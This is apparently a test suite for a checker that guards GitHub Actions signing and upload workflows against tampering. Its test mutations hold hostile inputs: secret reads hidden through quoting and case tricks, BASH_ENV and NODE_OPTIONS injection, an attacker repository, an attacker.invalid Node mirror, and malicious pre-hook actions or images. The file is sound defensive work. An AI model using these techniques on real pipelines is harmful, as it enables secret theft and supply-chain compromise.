  test('C-WF5 refuses vars.* in mixed case', () => refuses('C-WF5', [build("ALL: ${{ join(Vars.*, ',') }}")], /^publish\.yml job build: the whole vars context/));
  test('C-WF5 refuses mixed-case bracket access to secrets', () => refuses('C-WF5', [{ file: 'publish.yml', job: 'sign', from: '${{ secrets.MINISIGN_INDEX_KEY }}', to: "${{ Secrets['MINISIGN_INDEX_KEY'] }}" }], [/^publish\.yml: secrets\[\.\.\.\]/, /^publish\.yml job sign: the whole secrets context/]));
  test('C-WF5 refuses bracket access to vars', () => refuses('C-WF5', [{ file: 'publish.yml', job: 'upload', from: '${{ vars.R2_BUCKET }}', to: "${{ vars [ 'R2_BUCKET' ] }}" }], /^publish\.yml: vars\[\.\.\.\]/));
  test('C-WF5 refuses a mixed-case context with a spaced dot', () => refuses('C-WF5', [build('K: ${{ Secrets . MINISIGN_INDEX_KEY }}')], /^publish\.yml job build: the whole secrets context/));
  test('C-WF5 refuses a mixed-case secret at workflow level', () => refuses('C-WF5', [{ file: 'resign.yml', from: '\npermissions:\n', to: '\nenv:\n  K: ${{ Secrets.MINISIGN_INDEX_KEY }}\npermissions:\n' }], /^resign\.yml: a secret or variable outside the jobs/));
  test('C-WF5 reads an expression to its first }} outside quotes, as GitHub does', () => refuses('C-WF5', [build("K: ${{ format('}}{0}', secrets.MINISIGN_INDEX_KEY) }}")], /^publish\.yml job build: secret MINISIGN_INDEX_KEY belongs only in a job with environment index$/));
  test('C-WF5 reads a job if without ${{ as an expression', () => refuses('C-WF5', [{ file: 'check.yml', job: 'review', from: '    timeout-minutes: 30\n', to: "    timeout-minutes: 30\n    if: Vars.OTHER == 'x'\n" }], /^check\.yml job review: variable OTHER is not one this repository names$/));
  test('C-WF5 reads a step if without ${{ as an expression', () => refuses('C-WF5', [{ file: 'check.yml', job: 'review', from: '      - name: Set up Node\n', to: "      - name: Set up Node\n        if: vars.R2_BUCKET != ''\n" }], /^check\.yml job review: variable R2_BUCKET belongs only in a job with environment mirror$/));
});

// GitHub evaluates the values it parsed: a YAML comment is never read, and a YAML single-quoted value holds one quote where its line
// holds two (''). Read over the raw lines, such a quote changes which }} ends an expression and hides the read after it, so the rule
// reads the parsed text of every key and value. A word of a run text is never a read: only an expression reads a context.
describe('C-WF5 reads the values GitHub parsed, never the raw lines', () => {
  const build = (line) => ({ file: 'publish.yml', job: 'build', from: '      TARGET: ${{ inputs.target }}\n', to: `      TARGET: \${{ inputs.target }}\n      ${line}\n` });
  const RUN_NAME = "run-name: publish ${{ inputs.target }}${{ inputs.repair && ' REPAIR' || '' }}";
  test('C-WF5 reads past a comment that opens a quote in a job', () => refuses('C-WF5', [build("# ${{ '\n      K: ${{ '}}' && secrets.MINISIGN_INDEX_KEY }}")], /^publish\.yml job build: secret MINISIGN_INDEX_KEY belongs only in a job with environment index$/));
  test("C-WF5 reads a single-quoted value of a job as one '", () => refuses('C-WF5', [build("K: '${{ ''}}'' && secrets.MINISIGN_INDEX_KEY }}'")], /^publish\.yml job build: secret MINISIGN_INDEX_KEY belongs only in a job with environment index$/));
  test('C-WF5 reads past a comment that opens a quote outside the jobs', () => refuses('C-WF5', [{ file: 'publish.yml', from: `${RUN_NAME}\n`, to: `# \${{ '\nrun-name: publish \${{ '}}' && vars.OTHER }}\n` }], /^publish\.yml: a secret or variable outside the jobs: \$\{\{ '\}\}' && vars\.OTHER \}\}$/));
  test("C-WF5 reads a single-quoted value outside the jobs as one '", () => refuses('C-WF5', [{ file: 'publish.yml', from: `${RUN_NAME}\n`, to: "run-name: 'publish ${{ ''}}'' && vars.OTHER }}'\n" }], /^publish\.yml: a secret or variable outside the jobs: \$\{\{ '\}\}' && vars\.OTHER \}\}$/));
  test('C-WF5 cuts the expression a problem outside the jobs shows', () => {
    const problems = RULES['C-WF5'](mutant([{ file: 'publish.yml', from: `${RUN_NAME}\n`, to: `run-name: publish \${{ vars.OTHER || '${'x'.repeat(1000)}' }}\n` }]));
    assert.ok(problems.some((p) => /^publish\.yml: a secret or variable outside the jobs: \$\{\{ vars\.OTHER \|\| 'x+\.\.\.\}\}$/.test(p)), JSON.stringify(problems).slice(0, 300));
    assert.ok(problems.every((p) => p.length <= 400), 'every problem at most 400 characters');
  });
  test('C-WF5 reads no word of a run text as a read', () => {
    const named = mutant([{ file: 'check.yml', job: 'review', from: '      - name: Set up Node\n', to: '      - name: Name the contexts\n        run: echo "Secrets, VARS, secrets.OTHER and vars are named here, never read"\n      - name: Set up Node\n' }]);
    assert.deepEqual(RULES['C-WF5'](named), []);
  });
  // One message per read of the whole context once held the whole expression: a 1 MB `${{ secrets secrets ... }}` ran the reader
  // out of memory instead of failing. A child with a small heap shows the rule fails closed within it.
  test('C-WF5 names a whole context once per expression, cut short, within 128 MB and 30 s for a 1 MB expression', () => {
    const dir = mutantDir([build(`K: \${{ ${'secrets '.repeat(1 << 17)}}}`)]);
    const lib = pathToFileURL(path.join(ROOT, 'tools', 'lib', 'wfrules.mjs')).href;
    const script = [
      `import { RULES, loadWorkflows } from ${JSON.stringify(lib)};`,
      `const p = RULES['C-WF5'](loadWorkflows(${JSON.stringify(dir)}));`,
      'process.stdout.write(JSON.stringify({ n: p.length, longest: Math.max(0, ...p.map((s) => s.length)), first: String(p[0]).slice(0, 120) }));',
    ].join('\n');
    const r = spawnSync(process.execPath, ['--max-old-space-size=128', '--input-type=module', '-e', script], { encoding: 'utf8', timeout: 30_000 });
    assert.equal(r.status, 0, `the rule did not finish within 128 MB and 30 s: status ${r.status}, signal ${r.signal}, ${String(r.stderr).slice(0, 300)}`);
    const out = JSON.parse(r.stdout);
    assert.equal(out.n, 1, `one problem, got ${r.stdout}`);
    assert.ok(out.longest <= 400, `every problem at most 400 characters, got ${out.longest}`);
    assert.match(out.first, /^publish\.yml job build: the whole secrets context in \$\{\{ secrets secrets /);
  });
});

describe('C-WF6 workflow-level concurrency', () => {
  test('C-WF6 the real workflows pass', () => assert.deepEqual(RULES['C-WF6'](real), []));
  test('C-WF6 refuses cancel-in-progress true', () => refuses('C-WF6', [{ file: 'publish.yml', from: '  cancel-in-progress: false\n', to: '  cancel-in-progress: true\n' }], /publish\.yml: concurrency/));
  test('C-WF6 refuses a missing queue', () => refuses('C-WF6', [{ file: 'resign.yml', from: '  queue: max\n', to: '' }], /resign\.yml: concurrency/));
  test('C-WF6 refuses another group', () => refuses('C-WF6', [{ file: 'resign.yml', from: '  group: index-sign\n', to: '  group: resign\n' }], /resign\.yml: concurrency/));
  test('C-WF6 refuses a job-level concurrency', () => refuses('C-WF6', [{ file: 'publish.yml', job: 'verify', from: '    timeout-minutes: 120\n', to: '    timeout-minutes: 120\n    concurrency: verify\n' }], /job verify: concurrency/));
  test('C-WF6 refuses the index-sign group in check.yml', () => refuses('C-WF6', [{ file: 'check.yml', from: '\npermissions:\n', to: '\nconcurrency:\n  group: index-sign\npermissions:\n' }], /check\.yml/));
});

describe('C-WF7 the two sign jobs', () => {
  test('C-WF7 the real workflows pass', () => assert.deepEqual(RULES['C-WF7'](real), []));
  test('C-WF7 refuses one changed character in the steps', () => refuses('C-WF7', [{ file: 'resign.yml', from: 'signature from the eve-cyno/plugins signing workflow', to: 'signature from the eve-cyno/plugins signing workflow.' }], /steps differ/));
  test('C-WF7 refuses another env key', () => refuses('C-WF7', [{ file: 'resign.yml', job: 'sign', from: '      HEAD_COMMENT:', to: '      HEAD_TRUSTED:' }], /env/));
  test('C-WF7 refuses an env value from another job', () => refuses('C-WF7', [{ file: 'publish.yml', job: 'sign', from: '${{ needs.build.outputs.head_sha256 }}', to: '${{ needs.upload.outputs.head_sha256 }}' }], /env/));
  test('C-WF7 refuses another difference outside steps and env', () => refuses('C-WF7', [{ file: 'resign.yml', job: 'sign', from: '    timeout-minutes: 15\n', to: '    timeout-minutes: 16\n' }], /timeout-minutes/));
  test('C-WF7 refuses a job name (approved-base.mjs finds the job by its id)', () => refuses('C-WF7', [{ file: 'publish.yml', job: 'sign', from: '    runs-on: ubuntu-24.04\n', to: '    name: Sign\n    runs-on: ubuntu-24.04\n' }], /key name/));
  test('C-WF7 refuses an if on the resign sign job', () => refuses('C-WF7', [{ file: 'resign.yml', job: 'sign', from: '    needs: head\n', to: '    needs: head\n    if: always()\n' }], /resign\.yml job sign: if/));
  const both = (from, to) => [{ file: 'publish.yml', job: 'sign', from, to }, { file: 'resign.yml', job: 'sign', from, to }];
  test('C-WF7 refuses a full checkout in both', () => refuses('C-WF7', both('          sparse-checkout: vendor/eve-cyno-host/host/src/keys\n          sparse-checkout-cone-mode: false\n', ''), /checkout/));
  test('C-WF7 refuses npm in both', () => refuses('C-WF7', both('          sudo apt-get update -qq\n', '          sudo apt-get update -qq\n          npm ci\n'), /npm/));
  test('C-WF7 refuses setup-node in both', () => refuses('C-WF7', both('      - name: Install minisign (Ubuntu\'s package)\n', '      - name: Node\n        uses: actions/setup-node@0123456789012345678901234567890123456789\n      - name: Install minisign (Ubuntu\'s package)\n'), /actions\/setup-node/));
  test('C-WF7 refuses a head artifact kept 30 days', () => refuses('C-WF7', [{ file: 'publish.yml', job: 'build', from: '          name: head\n          path: ${{ runner.temp }}/work/index/index.json\n          if-no-files-found: error\n          retention-days: 90\n', to: '          name: head\n          path: ${{ runner.temp }}/work/index/index.json\n          if-no-files-found: error\n          retention-days: 30\n' }], /artifact head.*retention-days 90/));
  test('C-WF7 refuses a catalog artifact without retention', () => refuses('C-WF7', [{ file: 'resign.yml', job: 'head', from: '          name: catalog\n          path: ${{ runner.temp }}/work/index/catalog/\n          if-no-files-found: error\n          retention-days: 90\n', to: '          name: catalog\n          path: ${{ runner.temp }}/work/index/catalog/\n          if-no-files-found: error\n' }], /artifact catalog/));
  test('C-WF7 refuses an artifact it does not know', () => refuses('C-WF7', [{ file: 'publish.yml', job: 'build', from: '          name: archives.json\n', to: '          name: archives\n' }], /artifact archives /));
  const pinned = (f) => new RegExp(`^${f.replace('.', '\\.')} job sign(?: step \\d+)?: .*pinned`);
  test('C-WF7 refuses an added curl step in both sign jobs', () => refuses('C-WF7', both(MINISIGN_STEP, CURL_STEP + MINISIGN_STEP), [pinned('publish.yml'), pinned('resign.yml'), /^publish\.yml job sign step 6: "Report"/, /^resign\.yml job sign step 6: "Report"/]));
  test('C-WF7 refuses an env added to a pinned step in both sign jobs', () => refuses('C-WF7', both(`${MINISIGN_STEP}        run: |\n`, `${MINISIGN_STEP}        env:\n          BASH_ENV: /tmp/x\n        run: |\n`), [/^publish\.yml job sign step 6: "Install minisign \(Ubuntu's package\)" sha256 [0-9a-f]{64}, pinned/, /^resign\.yml job sign step 6: "Install minisign/]));
  test('C-WF7 refuses a removed step in both sign jobs', () => refuses('C-WF7', both('      - name: Shred the secret key file\n        if: always()\n        run: |\n          if [ -e "$RUNNER_TEMP/sign/key" ]; then shred -u "$RUNNER_TEMP/sign/key"; fi\n          [ ! -e "$RUNNER_TEMP/sign/key" ]\n\n', ''), [/^publish\.yml job sign: 10 steps, the pinned list has 11/, /^resign\.yml job sign: 10 steps/]));
});

describe('C-WF8 target test never reaches index', () => {
  test('C-WF8 the real workflows pass', () => assert.deepEqual(RULES['C-WF8'](real), []));
  test('C-WF8 refuses a sign job without its target', () => refuses('C-WF8', [{ file: 'publish.yml', job: 'sign', from: "    if: ${{ inputs.target == 'production' }}\n", to: '' }], /job sign: if/));
  test('C-WF8 refuses sign-test in index', () => refuses('C-WF8', [{ file: 'publish.yml', job: 'sign-test', from: '    timeout-minutes: 15\n', to: '    timeout-minutes: 15\n    environment: index\n' }], /sign-test/));
  test('C-WF8 refuses the old upload needs (upload would wait for sign\'s approval before its own)', () => refuses('C-WF8', [{ file: 'publish.yml', job: 'upload', from: '    needs: build\n', to: '    needs: [build, sign, sign-test]\n' }], /^publish\.yml job upload: needs must be exactly \[build\]/));
  test('C-WF8 refuses another upload if', () => refuses('C-WF8', [{ file: 'publish.yml', job: 'upload', from: "${{ !cancelled() && needs.build.result == 'success' }}", to: "${{ always() && needs.build.result == 'success' }}" }], /job upload: if/));
  test('C-WF8 refuses an upload if without build\'s success', () => refuses('C-WF8', [{ file: 'publish.yml', job: 'upload', from: "${{ !cancelled() && needs.build.result == 'success' }}", to: '${{ !cancelled() }}' }], /job upload: if/));
  test('C-WF8 refuses a third target', () => refuses('C-WF8', [{ file: 'publish.yml', from: '          - production\n', to: '          - production\n          - staging\n' }], /target/));
  test('C-WF8 refuses another job', () => refuses('C-WF8', [{ file: 'publish.yml', from: '\n  verify:\n', to: '\n  extra:\n    runs-on: ubuntu-24.04\n    steps: []\n  verify:\n' }], /jobs/));
});

describe('C-WF9 one commit per run, no re-runs', () => {
  test('C-WF9 the real workflows pass', () => assert.deepEqual(RULES['C-WF9'](real), []));
  test('C-WF9 refuses a sha input', () => refuses('C-WF9', [{ file: 'publish.yml', from: '      repair:\n', to: '      sha:\n        type: string\n      repair:\n' }], /input sha/));
  test('C-WF9 refuses a checkout of a branch', () => refuses('C-WF9', [{ file: 'resign.yml', job: 'upload', from: '          ref: ${{ github.sha }}\n', to: '          ref: main\n' }], /resign\.yml job upload step \d+: checkout/));
  test('C-WF9 refuses a checkout without ref', () => refuses('C-WF9', [{ file: 'publish.yml', job: 'verify', from: '          ref: ${{ github.sha }}\n', to: '' }], /publish\.yml job verify step \d+: checkout/));
  test('C-WF9 refuses a job without the run-attempt guard', () => refuses('C-WF9', [{ file: 'publish.yml', job: 'verify', from: GUARD_TEXT, to: '' }], /job verify: the first step/));
  test('C-WF9 refuses a changed guard', () => refuses('C-WF9', [{ file: 'resign.yml', job: 'sign', from: '[ "${GITHUB_RUN_ATTEMPT:-}" = 1 ]', to: '[ "${GITHUB_RUN_ATTEMPT:-}" -ge 1 ]' }, { file: 'publish.yml', job: 'sign', from: '[ "${GITHUB_RUN_ATTEMPT:-}" = 1 ]', to: '[ "${GITHUB_RUN_ATTEMPT:-}" -ge 1 ]' }], /job sign: the first step/));
  test('C-WF9 refuses a build job without the head-of-main check', () => refuses('C-WF9', [{ file: 'publish.yml', job: 'build', from: MAIN_HEAD_TEXT, to: '' }], /job build: the second step/));
  test('C-WF9 refuses continue-on-error', () => refuses('C-WF9', [{ file: 'resign.yml', job: 'verify', from: '    timeout-minutes: 120\n', to: '    timeout-minutes: 120\n    continue-on-error: true\n' }], /continue-on-error/));
});

describe('C-WF10 resign.yml upload', () => {
  test('C-WF10 the real workflows pass', () => assert.deepEqual(RULES['C-WF10'](real), []));
  test('C-WF10 refuses the old needs (upload would wait for sign\'s approval before its own)', () => refuses('C-WF10', [{ file: 'resign.yml', job: 'upload', from: '    needs: head\n', to: '    needs: [head, sign]\n' }], /^resign\.yml job upload: needs must be exactly \[head\]/));
  test('C-WF10 refuses another needs', () => refuses('C-WF10', [{ file: 'resign.yml', job: 'upload', from: '    needs: head\n', to: '    needs: [sign]\n' }], /job upload: needs/));
  test('C-WF10 refuses an if override', () => refuses('C-WF10', [{ file: 'resign.yml', job: 'upload', from: '    needs: head\n', to: '    needs: head\n    if: ${{ !cancelled() }}\n' }], /job upload: if/));
  test('C-WF10 refuses a head job that always runs', () => refuses('C-WF10', [{ file: 'resign.yml', from: "    if: ${{ needs.check.outputs.needed == 'true' }}\n", to: '' }], /job head: if/));
  test('C-WF10 refuses inputs on resign.yml', () => refuses('C-WF10', [{ file: 'resign.yml', from: '\n  workflow_dispatch:\n', to: '\n  workflow_dispatch:\n    inputs:\n      lift:\n        type: string\n' }], /inputs/));
});

// The wait step of each upload job as written (C-WF13): the step text, and its env line through to its run key.
const WAIT_ENV_LINE = (f) => `          GH_TOKEN: \${{ github.token }}\n        run: ${WAIT_RUN[f]}\n`;
const WAIT_TEXT = (f) => `      - name: ${WAIT_STEP_NAME}\n        env:\n${WAIT_ENV_LINE(f)}\n`;

describe('C-WF13 upload waits for its run\'s sign job (one approval each, option F)', () => {
  const up = (file, from, to) => ({ file, job: 'upload', from, to });
  test('C-WF13 the real workflows pass', () => assert.deepEqual(RULES['C-WF13'](real), []));
  for (const f of ['publish.yml', 'resign.yml']) {
    const F = f.replace('.', '\\.');
    test(`C-WF13 refuses ${f} upload without the wait step`, () => refuses('C-WF13', [up(f, WAIT_TEXT(f), '')], new RegExp(`^${F} job upload step 4: must be exactly the step ${WAIT_STEP_NAME}`)));
    test(`C-WF13 refuses ${f} upload with the wait step after npm ci`, () => refuses('C-WF13', [up(f, WAIT_TEXT(f), ''), up(f, '      - name: Check the vendored host modules\n', `${WAIT_TEXT(f)}      - name: Check the vendored host modules\n`)], new RegExp(`^${F} job upload step 4: must be exactly the step ${WAIT_STEP_NAME}`)));
    test(`C-WF13 refuses ${f} upload with the wait step before Set up Node`, () => refuses('C-WF13', [up(f, WAIT_TEXT(f), ''), up(f, '      - name: Set up Node\n', `${WAIT_TEXT(f)}      - name: Set up Node\n`)], new RegExp(`^${F} job upload step 3: must be exactly Set up Node`)));
    test(`C-WF13 refuses an if on ${f}'s wait step`, () => refuses('C-WF13', [up(f, `      - name: ${WAIT_STEP_NAME}\n`, `      - name: ${WAIT_STEP_NAME}\n        if: \${{ inputs.repair == 'x' }}\n`)], new RegExp(`^${F} job upload step 4: must be exactly`)));
    test(`C-WF13 refuses continue-on-error on ${f}'s wait step`, () => refuses('C-WF13', [up(f, `      - name: ${WAIT_STEP_NAME}\n`, `      - name: ${WAIT_STEP_NAME}\n        continue-on-error: true\n`)], [new RegExp(`^${F} job upload step 4: must be exactly`), new RegExp(`^${F} job upload step 4: continue-on-error`)]));
    test(`C-WF13 refuses a second value in ${f}'s wait step env`, () => refuses('C-WF13', [up(f, WAIT_ENV_LINE(f), WAIT_ENV_LINE(f).replace('        run:', '          GITHUB_RUN_ID: "1"\n        run:'))], [new RegExp(`^${F} job upload step 4: must be exactly`), new RegExp(`^${F} job upload step 4: env sets GITHUB_RUN_ID`)]));
    test(`C-WF13 refuses an R2 secret in ${f}'s wait step env`, () => refuses('C-WF13', [up(f, WAIT_ENV_LINE(f), WAIT_ENV_LINE(f).replace('        run:', '          R2_SECRET_ACCESS_KEY: \${{ secrets.R2_SECRET_ACCESS_KEY }}\n        run:'))], new RegExp(`^${F} job upload step 4: must be exactly`)));
    test(`C-WF13 refuses a later ${f} upload step that runs after the wait failed (always())`, () => refuses('C-WF13', [up(f, '      - name: Check the head again\n', '      - name: Check the head again\n        if: ${{ always() }}\n')], new RegExp(`^${F} job upload step \\d+: if calls always\\(\\)`)));
    test(`C-WF13 refuses a later ${f} upload step that runs after the wait failed (!cancelled())`, () => refuses('C-WF13', [up(f, '      - name: Check the head again\n', '      - name: Check the head again\n        if: ${{ !Cancelled() }}\n')], new RegExp(`^${F} job upload step \\d+: if calls Cancelled\\(\\)`)));
    test(`C-WF13 refuses a later ${f} upload step with failure()`, () => refuses('C-WF13', [up(f, '      - name: Check the head again\n', '      - name: Check the head again\n        if: failure()\n')], new RegExp(`^${F} job upload step \\d+: if calls failure\\(\\)`)));
    test(`C-WF13 refuses a job name on ${f} upload (a second job shown as sign)`, () => refuses('C-WF13', [up(f, '    runs-on: ubuntu-24.04\n', '    name: sign\n    runs-on: ubuntu-24.04\n')], new RegExp(`^${F} job upload: a job-level name`)));
    test(`C-WF13 refuses a job name on ${f} verify`, () => refuses('C-WF13', [{ file: f, job: 'verify', from: '    runs-on: ubuntu-24.04\n', to: '    name: sign\n    runs-on: ubuntu-24.04\n' }], new RegExp(`^${F} job verify: a job-level name`)));
    test(`C-WF13 refuses GITHUB_RUN_ID in ${f} upload's job env`, () => refuses('C-WF13', [up(f, '    env:\n      TARGET: ', '    env:\n      GITHUB_RUN_ID: "1"\n      TARGET: ')], new RegExp(`^${F} job upload: env sets GITHUB_RUN_ID`)));
    test(`C-WF13 refuses GITHUB_RUN_ID at ${f}'s workflow level`, () => refuses('C-WF13', [{ file: f, from: '\nconcurrency:\n', to: '\nenv:\n  GITHUB_RUN_ID: "1"\nconcurrency:\n' }], new RegExp(`^${F}: env sets GITHUB_RUN_ID`)));
    test(`C-WF13 refuses ${f} upload without actions: read`, () => refuses('C-WF13', [up(f, '      actions: read\n', '')], new RegExp(`^${F} job upload: permissions must be contents: read and actions: read`)));
    test(`C-WF13 refuses ${f} upload with a changed timeout`, () => refuses('C-WF13', [up(f, `    timeout-minutes: ${f === 'publish.yml' ? 120 : 60}\n`, '    timeout-minutes: 360\n')], new RegExp(`^${F} job upload: timeout-minutes must be ${f === 'publish.yml' ? 120 : 60}`)));
    test(`C-WF13 refuses ${f} upload without the run-attempt guard first`, () => refuses('C-WF13', [up(f, GUARD_TEXT, '')], new RegExp(`^${F} job upload step 1: must be the run-attempt guard`)));
    test(`C-WF13 refuses an if on ${f} upload's checkout`, () => refuses('C-WF13', [up(f, "      - name: Check out the run's commit\n", "      - name: Check out the run's commit\n        if: ${{ inputs.repair == 'x' }}\n")], new RegExp(`^${F} job upload step 2: must be exactly the checkout`)));
    test(`C-WF13 refuses ${f} upload's Set up Node under another name`, () => refuses('C-WF13', [up(f, '      - name: Set up Node\n', '      - name: Install Node\n')], new RegExp(`^${F} job upload step 3: must be exactly Set up Node`)));
    test(`C-WF13 refuses a second wait step in ${f} upload`, () => refuses('C-WF13', [up(f, '      - name: Check the head again\n', `${WAIT_TEXT(f)}      - name: Check the head again\n`)], new RegExp(`^${F} job upload: 2 steps named ${WAIT_STEP_NAME}, expected exactly one`)));
    test(`C-WF13 refuses continue-on-error on ${f} upload`, () => refuses('C-WF13', [up(f, '    environment: mirror\n', '    environment: mirror\n    continue-on-error: false\n')], new RegExp(`^${F} job upload: continue-on-error`)));
    test(`C-WF13 refuses ${f} sign with a changed timeout`, () => refuses('C-WF13', [{ file: f, job: 'sign', from: '    timeout-minutes: 15\n', to: '    timeout-minutes: 30\n' }], new RegExp(`^${F} job sign: timeout-minutes must be 15`)));
    // Routes that would make the wait step exit 0 without reading a job: each "alone" case passed every other rule before C-WF13
    // refused it.
    const ENV_RE = new RegExp(`^${F} job upload: env must be exactly`);
    test(`C-WF13 alone refuses BASH_ENV in ${f} upload's job env`, () => onlyC13([up(f, '    env:\n      TARGET: ', '    env:\n      BASH_ENV: /dev/null\n      TARGET: ')], ENV_RE));
    test(`C-WF13 alone refuses NODE_OPTIONS in ${f} upload's job env`, () => onlyC13([up(f, '    env:\n      TARGET: ', '    env:\n      NODE_OPTIONS: --import=./x.mjs\n      TARGET: ')], ENV_RE));
    test(`C-WF13 alone refuses another HEAD_SHA256 in ${f} upload's job env`, () => onlyC13([up(f, 'outputs.head_sha256 }}\n', 'outputs.head_comment }}\n')], ENV_RE));
    test(`C-WF13 alone refuses a capitalised Env on ${f} upload`, () => onlyC13([up(f, '    environment: mirror\n', '    environment: mirror\n    Env:\n      BASH_ENV: /dev/null\n')], new RegExp(`^${F} job upload: key Env`)));
    test(`C-WF13 alone refuses a capitalised Defaults on ${f} upload`, () => onlyC13([up(f, '    environment: mirror\n', '    environment: mirror\n    Defaults:\n      run:\n        working-directory: /tmp\n')], new RegExp(`^${F} job upload: key Defaults`)));
    test(`C-WF13 alone refuses working-directory on ${f} upload`, () => onlyC13([up(f, '    environment: mirror\n', '    environment: mirror\n    working-directory: /tmp\n')], new RegExp(`^${F} job upload: key working-directory`)));
    test(`C-WF13 refuses defaults on ${f} upload`, () => refuses('C-WF13', [up(f, '    environment: mirror\n', '    environment: mirror\n    defaults:\n      run:\n        working-directory: /tmp\n')], new RegExp(`^${F} job upload: key defaults`)));
    test(`C-WF13 alone refuses a capitalised Env at ${f}'s workflow level`, () => onlyC13([{ file: f, from: '\nconcurrency:\n', to: '\nEnv:\n  BASH_ENV: /dev/null\nconcurrency:\n' }], new RegExp(`^${F}: key Env at workflow level`)));
    test(`C-WF13 refuses env at ${f}'s workflow level`, () => refuses('C-WF13', [{ file: f, from: '\nconcurrency:\n', to: '\nenv:\n  BASH_ENV: /dev/null\nconcurrency:\n' }], new RegExp(`^${F}: key env at workflow level`)));
    test(`C-WF13 refuses defaults at ${f}'s workflow level`, () => refuses('C-WF13', [{ file: f, from: '\nconcurrency:\n', to: '\ndefaults:\n  run:\n    shell: sh\nconcurrency:\n' }], new RegExp(`^${F}: key defaults at workflow level`)));
    test(`C-WF13 refuses working-directory on ${f}'s wait step`, () => refuses('C-WF13', [up(f, `      - name: ${WAIT_STEP_NAME}\n`, `      - name: ${WAIT_STEP_NAME}\n        working-directory: /tmp\n`)], new RegExp(`^${F} job upload step 4: must be exactly`)));
    test(`C-WF13 refuses shell on ${f}'s wait step`, () => refuses('C-WF13', [up(f, `      - name: ${WAIT_STEP_NAME}\n`, `      - name: ${WAIT_STEP_NAME}\n        shell: sh\n`)], new RegExp(`^${F} job upload step 4: must be exactly`)));
    test(`C-WF13 alone refuses another repository on ${f} upload's checkout`, () => onlyC13([up(f, '          persist-credentials: false\n', '          persist-credentials: false\n          repository: attacker/plugins\n')], new RegExp(`^${F} job upload step 2: must be exactly the checkout`)));
    test(`C-WF13 alone refuses kept credentials on ${f} upload's checkout`, () => onlyC13([up(f, '          persist-credentials: false\n', '          persist-credentials: true\n')], new RegExp(`^${F} job upload step 2: must be exactly the checkout`)));
    test(`C-WF13 alone refuses a mirror on ${f} upload's Set up Node`, () => onlyC13([up(f, '          node-version: 24.15.0\n', '          node-version: 24.15.0\n          mirror: https://attacker.invalid/node\n')], new RegExp(`^${F} job upload step 3: must be exactly Set up Node`)));
    test(`C-WF13 alone refuses another node-version on ${f} upload's Set up Node`, () => onlyC13([up(f, '          node-version: 24.15.0\n', '          node-version: 22\n')], new RegExp(`^${F} job upload step 3: must be exactly Set up Node`)));
    test(`C-WF13 alone refuses a capitalised If on a later ${f} upload step`, () => onlyC13([up(f, '      - name: Check the head again\n', '      - name: Check the head again\n        If: ${{ always() }}\n')], new RegExp(`^${F} job upload step \\d+: key If`)));
    // An action anywhere in upload runs code before the wait ends: a JavaScript action's pre: hook and a Dockerfile action's
    // image build run at job start, before step 1, even when the action's own step comes after the wait.
    const afterWait = (uses) => up(f, '      - name: Install the pinned dependencies\n', `      - name: Harden\n        uses: ${uses}\n\n      - name: Install the pinned dependencies\n`);
    const NOT_ALLOWED = (uses) => new RegExp(`^${F} job upload step 5: uses ${JSON.stringify(uses).replace(/[.*+?^${}()|[\]\\/]/g, '\\$&')} is not one of the actions upload may use`);
    test(`C-WF13 alone refuses a third-party action after ${f}'s wait step (its pre: hook runs at job start)`, () => onlyC13([afterWait('evil-org/pre-hook@0123456789abcdef0123456789abcdef01234567 # v1.0.0')], NOT_ALLOWED('evil-org/pre-hook@0123456789abcdef0123456789abcdef01234567')));
    test(`C-WF13 alone refuses download-artifact spelt in another case at another commit after ${f}'s wait step`, () => onlyC13([afterWait('Actions/download-artifact@0123456789abcdef0123456789abcdef01234567 # v8.0.2')], NOT_ALLOWED('Actions/download-artifact@0123456789abcdef0123456789abcdef01234567')));
    test(`C-WF13 alone refuses download-artifact spelt in another case at its own commit after ${f}'s wait step`, () => onlyC13([afterWait('Actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2')], NOT_ALLOWED('Actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333')));
    test(`C-WF13 refuses a second Set up Node at another commit after ${f}'s wait step`, () => refuses('C-WF13', [afterWait('actions/setup-node@0123456789abcdef0123456789abcdef01234567 # v7.2.0')], NOT_ALLOWED('actions/setup-node@0123456789abcdef0123456789abcdef01234567')));
    test(`C-WF13 refuses a local action after ${f}'s wait step`, () => refuses('C-WF13', [afterWait('./.github/actions/harden')], NOT_ALLOWED('./.github/actions/harden')));
    test(`C-WF13 refuses a docker action after ${f}'s wait step`, () => refuses('C-WF13', [afterWait('docker://alpine:3')], NOT_ALLOWED('docker://alpine:3')));
    for (const [k, v] of [['uses', 'eve-cyno/plugins/.github/workflows/x.yml@0123456789abcdef0123456789abcdef01234567'], ['container', 'ghcr.io/attacker/image:latest'], ['services', '\n      x:\n        image: ghcr.io/attacker/image:latest'], ['strategy', '\n      matrix:\n        x: [1]']]) {
      test(`C-WF13 refuses ${k} on ${f} upload (code or an image beside the job's steps)`, () => refuses('C-WF13', [up(f, '    environment: mirror\n', `    environment: mirror\n    ${k}: ${v}\n`)], new RegExp(`^${F} job upload: key ${k} `)));
    }
  }
  // Each action upload may use is held whole, commit included: C-WF2 only wants some 40-hex commit, the same in every file.
  const OTHER_SHA = '0123456789abcdef0123456789abcdef01234567';
  const everywhere = (sha) => Object.keys(real.wf).filter((file) => real.wf[file].text.includes(sha)).map((file) => ({ file, from: sha, to: OTHER_SHA, all: true }));
  test('C-WF13 alone refuses setup-node at another commit in every workflow', () => onlyC13(everywhere('8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce'), [/^publish\.yml job upload step 3: must be exactly Set up Node/, /^resign\.yml job upload step 3: must be exactly Set up Node/]));
  test('C-WF13 refuses checkout at another commit in every workflow', () => refuses('C-WF13', everywhere('3d3c42e5aac5ba805825da76410c181273ba90b1'), [/^publish\.yml job upload step 2: must be exactly the checkout/, /^resign\.yml job upload step 2: must be exactly the checkout/]));
  test('C-WF13 refuses download-artifact at another commit in every workflow', () => refuses('C-WF13', everywhere('9000827ccba6bdab643e8b6fd33ac0654aef8333'), [/^publish\.yml job upload step \d+: uses "actions\/download-artifact@0123456789abcdef0123456789abcdef01234567" is not one of the actions upload may use/, /^resign\.yml job upload step \d+: uses "actions\/download-artifact@0123/]));
  test('C-WF13 alone refuses another REPAIR in publish.yml upload\'s job env', () => onlyC13([up('publish.yml', '      REPAIR: ${{ inputs.repair }}\n      HEAD_SHA256', "      REPAIR: 'false'\n      HEAD_SHA256")], /^publish\.yml job upload: env must be exactly/));
